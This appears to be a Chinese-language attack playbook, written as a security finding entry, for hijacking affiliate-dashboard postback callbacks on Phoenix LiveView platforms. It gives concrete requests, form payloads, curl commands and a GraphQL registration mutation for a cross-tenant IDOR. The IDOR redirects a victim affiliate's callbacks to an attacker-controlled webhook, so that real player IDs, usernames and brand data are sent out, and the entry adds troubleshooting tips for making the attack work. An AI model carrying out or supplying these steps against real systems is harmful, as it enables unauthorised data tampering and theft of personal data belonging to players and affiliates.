# 联盟后台 postback 回调劫持闭环：跨租户改写 + 后端真实投递（hackney/无签名）+ 变量字段明文外发玩家身份

## 适用面
联盟/代理后台的 Postbacks 配置页（事件类型常见 registration / deposit / FTD / FTB）。
目标常为 Elixir/Phoenix + LiveView 表单，回调由平台后端异步发起（默认 HTTP 客户端 hackney）。
同一打法适用于任何「可自助配置回调 URL + 变量字段 + 平台后台异步派发」的联盟系统，
包括 white-label 博彩/交易所的 partner 后台。

## 前置
1. 一个**已审批**的联盟账号会话（cookie 形如 `affiliate_session_v4`，或等价 Bearer）。
2. 第二个自控已审批账号（不同租户），用于证明跨租户改写；其名下需有一个可用归因资产。
3. 该账号名下可用的推广链接（creative/go 域名，落地参数带 `aff_id` / `asset_id`）。
4. 一个公网可达、**可事后回读**的监听端（webhook.site token 或自建 HTTP），能记录并回读：
   method / path / query / headers / 来源 IP / UA / 时间。
5. 品牌站可自助注册，注册请求能带 `refAff`（GraphQL `RegisterMutation` 或 REST）。

## 步骤

### 1. 读配置面
```
GET /affiliate/dashboard/postbacks HTTP/1.1
Host: <AFFILIATE_HOST>
Cookie: affiliate_session_v4=<SESSION>
```
判据：表格按事件类型列出 postback 行（每条全局递增 id + Enabled/Disabled）；
页面通常**没有** test / fire / retry 按钮 → 不能手工触发，只能靠真实转化事件。
（若页面有 `?selected=<PID>` 抽屉形态，先测跨租户改写，见第 9 节与关联条目。）

### 2. 写配置（LiveView 必须真浏览器）
直接向服务器 POST 普通表单无效，必须由浏览器发出 LiveView 事件。
打开 `/affiliate/dashboard/postbacks?selected=<PID>`，抽屉提交：
```
postback[url]=https://<WEBHOOK>/<TOKEN>/<MARK>?m=<MARK>
postback[status]=true
postback[brand_name]=BN{{7*7}}
postback[brand_id]=BID<%=7*7%>
postback[player_username]=PU#{7*7}
postback[player_id]=PID${7*7}
```
成功回包：
```json
{"status":"ok","response":{}}
```
等价 WebSocket 事件 value（urlencode 后）：
```
postback%5Burl%5D=...&postback%5Bstatus%5D=true&postback%5Bbrand_name%5D=...
```

### 3. 回读落库（排除 UI 假成功）
```bash
curl -sS --noproxy '*' -b 'affiliate_session_v4=<SESSION>' \
  'https://<AFFILIATE_HOST>/affiliate/dashboard/postbacks?selected=<PID>' -o after.html
```
判据：SSR 表单 `input name="postback[url]"` / `postback[brand_name]` / `postback[brand_id]` /
`postback[player_username]` / `postback[player_id]` 的 value 与提交值**逐字节一致**；
表格行变为 `<MARK> | Enabled`，页面长度变化（示例 54503 → 54652B）。

### 4. 变量字段机制（本条核心取证点，别误解）
回调载荷 = **静态 URL 原文** + **「变量字段的值」当作 query 参数名 + 平台追加的真实转化值**。
即：`postback[<field>]` 里填的字符串会成为回调 URL 的参数名，平台把该字段的真实值接在 `=` 后面。

配置示例（URL 侧故意留占位符，同时验证是否求值）：
```
postback[url]=https://<WEBHOOK>/<TOKEN>/<MARK>?m=<MARK>&c1={click_id}&c3=[player_id]&c5=${click_id}&c6={{secret_key_base}}&c7=<%=7*7%>
postback[brand_name]=BN{{7*7}}
postback[brand_id]=BID<%=7*7%>
postback[player_username]=PU#{7*7}
postback[player_id]=PID${7*7}
```
实际到达的回调（示意）：
```
GET /<MARK>?m=<MARK>&c1={click_id}&c3=[player_id]&c5=${click_id}&c6={{secret_key_base}}&c7=<%=7*7%>
    &BID<%=7*7%>=<brand_id 数字>&BN{{7*7}}=<brand 域名>&PID${7*7}=<player_id 数字>&PU#{7*7}=<player_username>&
```
可外带的真实字段（实测出现）：
`brand_name`（品牌域名）、`brand_id`（数字）、`player_id`（数字主键）、`player_username`。
→ 这就是「真实转化数据」的取法；参数名可自定义，便于在监听端直接落表。

### 5. 无签名判据
回调请求头只有 `user-agent` 与 `host`（UA = `hackney/1.25.0`，来源为平台出口 IP），
**没有任何 HMAC / 签名 / 时间戳头**。
判定含义：
- 接收方无法校验回调真伪；
- 被劫持的请求与正常请求不可区分，受害方与其对接方都识破不了；
- 不要指望「伪造签名」这条路——平台根本不提供来源认证。

### 6. 造一次真实转化
从 creative 落地页取 `refAff`（`aff_id` / `asset_id` / `click_id`），按该串自助注册测试玩家：
```
POST /graphql
Content-Type: application/json
Origin: https://<BRAND>
x-unique-device-id: <DEVICE_ID>

{"operationName":"RegisterMutation","variables":{"input":{"site":"<brand>","username":"<TEST_PLAYER>","email":"<EMAIL>","dateOfBirth":631152000,"password":"<PASS>","cid":"<DEVICE_ID>","refAff":"aff_id=<AFF_ID>&asset_id=<ASSET_ID>&click_id=<CLICK_ID>&referrer_url=&source=<SRC>","refCode":"","language":"en","offers":false}},"query":"mutation RegisterMutation($input:UserManagementRegisterAsUserInput!){userManagementRegisterAsUser(input:$input){token sessionId userManagement{currentUser{username}} errors{message}}}"}
```
判据：HTTP 200 且 `data.userManagementRegisterAsUser.token` 非空。
（`click_id` 可用随机 UUID，见负结论。）

### 7. 监听取证（判据，四条同时成立即定性）
```
GET https://webhook.site/token/<TOKEN>/requests?sorting=newest
```
1. 静态 url / marker 与配置完全一致，时间在注册后数秒内（实测 2–3 秒，跨租户链另一轮 12 秒内）；
2. 来源 IP 是**平台出口**（非本机）；`user_agent=hackney/1.25.0`（服务端 HTTP 客户端，非浏览器）；
3. 变量字段对应的参数名/值成对出现，值为真实 `player_id` / `player_username` / `brand`；
4. 请求头**无任何签名字段**。
→ 证明回调由平台后端异步发起，可作为「事件派发通道」被劫持并外带真实转化数据。

### 8. 影响链
把自己的 postback 换成受害联盟的记录（跨租户改写，见第 9 节与关联条目）。
受害方此后的 registration / deposit / FTD 事件会持续打到验证者监听端，
实时给出其新增玩家数字 id、username、品牌与转化事件；
因无签名，受害方与其对接方均无法识破或拒收。

### 9. 跨租户端到端闭环（实测判据，finding#627）
前置：两个已审批联盟账号 A（攻击者）/ B（受害基线），不同租户、不同 affiliate_id；B 名下有一个可用归因资产（asset_id）。

1) **跨租户读**：A 会话 `GET /affiliate/dashboard/postbacks?selected=<B_PID>` → 200，表格只列 A 自己的行，但抽屉 `input[name="postback[url]"]` 预填 B 的私有 registration postback。
2) **跨租户写**：真实 Chromium（LiveView）打开同一 URL，提交 `postback[url]=https://<WEBHOOK>/<MARK>?m=<MARK>`、`postback[status]=true` → `phx_reply {"status":"ok","response":{}}`。
3) **B 独立回读**：用 **B 自己的** `affiliate_session_v4` GET `/affiliate/dashboard/postbacks` → 200，row-1 文本形如 `Postback for registration <我方 marker> Enabled`；B 原 marker 消失，A 自身行不变。
4) **用 B 的归因资产造转化**：`refAff=aff_id=<B_AFF_ID>&asset_id=<B_ASSET_ID>&click_id=<任意 UUID>` 走品牌站 `RegisterMutation` 注册测试玩家 → 200 返回 token/sessionId。
5) **平台后端真实投递**：注册后约 12 秒内接收端收到：
```
GET /<MARK>?m=<MARK>&brand_id=<B 的品牌 id>&brand_name=<B 品牌域名>&player_id=<数字>&player_username=<测试玩家>& HTTP/1.1
User-Agent: hackney/1.25.0
```
来源 IP 为平台出口（实测 3.126.49.151，Amazon DE），**无任何签名头**。
6) **第二通道佐证归属**：B 会话 `GET /affiliate/player/list` → 200，正文含该 `player_id` 与 `player_username`；A 的玩家列表**不含** → 转化确实记在 B 名下。

判据（六条齐 → 端到端成立）：跨租户读 ✔ + 服务端受理跨租户写 ✔ + B 独立回读落库 ✔ + 用 B 的 aff_id/asset_id 注册成功 ✔ + 平台后端投递带 B 的真实玩家标识 ✔ + B 的玩家列表出现该玩家而 A 的不含 ✔。

注意：
- 回调 marker 要唯一且区分大小写（本轮 `REG27300` / `B27300REG`），避免两个租户的记录混淆。
- 接收端优先选可实时推送+事后回读的（requestcatcher WS / webhook.site API），否则容易错过数秒级投递。
- 用 B 的 asset 注册出来的玩家只能出现在 B 的列表里；若出现在 A 列表说明 refAff 用错（归因到 A），此时回调虽到达但**不算**跨租户转化。

## 负结论（实测证否，别再耗轮次）
| 假设 | 实测结果 |
|---|---|
| URL 里的 `{click_id}` / `{{click_id}}` / `[player_id]` / `<%=7*7%>` / `{{secret_key_base}}` 会被模板求值 | 全部**原样透传、不求值**。拿不到 secret_key_base / ERB 结果 / i18n 变量，此路不通 |
| `click_id` 参与归因校验 | 只按 `aff_id` / `asset_id` 归属；伪造/随机 click_id 仍正常归因并触发回调 |
| 未付款的 NEW 订单会触发 deposit / FTD 回调 | 不下单付款（如 10 CAD 未支付）不触发 deposit 级回调；要拿该级数据必须真实付款，或劫持他人已付款事件 |

## 失败常见原因
| 现象 | 原因 |
|---|---|
| 保存成功但监听无请求 | `postback[status]` 未置 true；或该事件类型归因未落库 |
| 监听里只有浏览器侧请求 | UA 是浏览器、Referer 是品牌页 → 前端埋点，不是服务端投递 |
| 注册成功但无 registration 事件 | `refAff` 被落地页丢弃；或该品牌只在 deposit/FTD 触发 |
| 请求延迟数分钟 | 平台有重试 / 批处理队列 |
| 监听始终为空 | 平台对回调域名有白名单 / 强制 https / 需域名备案 |
| 变量字段名出现在 URL 但值为空 | 该品牌未采集该字段（或该事件类型不带）；换字段或换事件类型 |
| 回调带了玩家，但 B 的玩家列表没有 | 注册时用了 A 的 aff_id/asset_id（归因到 A），非跨租户转化，重取 B 的推广链接 |
| B 的页面看不到改动 | 改的是 A 自己的记录；用 `?selected=` 时先确认抽屉里预填的是 B 的 URL marker |

## 关联
- 跨租户 postback 改写（IDOR read+write）：kb `affiliates-partners-postbacks-selected-cross-tenant-idor-rw`（finding#484 / #20196）。
- 本条目的第 9 节为跨租户**端到端**实证（finding#627）：受害租户的真实转化被投递到改写后的回调地址。
- postback[url] 不限协议（javascript: 落库并跨租户渲染，Chromium target=_blank 下未执行）：kb `affiliates-partners-postback-url-scheme-no-whitelist-js-uri`（finding#602）。